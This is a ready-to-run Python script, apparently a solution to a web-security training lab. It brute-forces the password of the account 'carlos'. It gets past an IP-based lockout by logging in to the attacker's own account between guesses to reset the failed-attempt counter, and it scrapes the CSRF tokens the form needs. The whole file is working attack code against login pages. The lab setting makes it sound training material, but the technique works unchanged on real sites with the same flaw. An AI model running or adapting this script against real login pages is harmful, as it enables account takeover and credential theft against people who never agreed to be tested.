#!/usr/bin/env python3
"""
Broken brute-force protection (IP block) - brute-force carlos's password.

The lab blocks your IP after a few consecutive FAILED logins, but a SUCCESSFUL
login resets that counter. So before every guess against the victim we log in
once to our own account (wiener:peter) to keep the counter low and avoid the
block.

Setup: put passwords.txt (one per line) in the same folder, then run:
    python bruteforce_ipblock.py
"""
import urllib.request, urllib.parse, urllib.error, http.cookiejar, re, ssl

BASE = "https://YOUR-LAB-ID.web-security-academy.net"   # <-- EDIT with your lab URL
MY_USER, MY_PASS = "wiener", "peter"
TARGET = "carlos"
TIMEOUT = 15
ctx = ssl.create_default_context()


def login(username, password):
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    )
    html = opener.open(BASE + "/login", timeout=TIMEOUT).read().decode("utf-8", "ignore")
    m = re.search(r'name=["\']?csrf["\']?\s+value=["\']([^"\']+)', html)
    data = {"username": username, "password": password}
    if m:
        data["csrf"] = m.group(1)
    body = urllib.parse.urlencode(data).encode()
    try:
        resp = opener.open(BASE + "/login", data=body, timeout=TIMEOUT)
        return resp.geturl(), resp.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.geturl(), e.read().decode("utf-8", "ignore")


def main():
    with open("passwords.txt", encoding="utf-8") as f:
        passwords = list(dict.fromkeys(p.strip() for p in f if p.strip()))

    for p in passwords:
        # 1) reset the IP failed-attempt counter with a successful login
        login(MY_USER, MY_PASS)
        # 2) one guess against the victim
        url, text = login(TARGET, p)
        blocked = "too many" in text.lower()
        failed = "Invalid username or password" in text
        success = ("my-account" in url) and not failed and not blocked
        print(f"{p:20} blocked={blocked} failed={failed} success={success}")
        if success:
            print(f"\n>>> SUCCESS  username='{TARGET}'  password='{p}'")
            print(f">>> landed on: {url}")
            return

    print("\nNo valid password found - use the lab's 'Candidate passwords' list.")


if __name__ == "__main__":
    main()
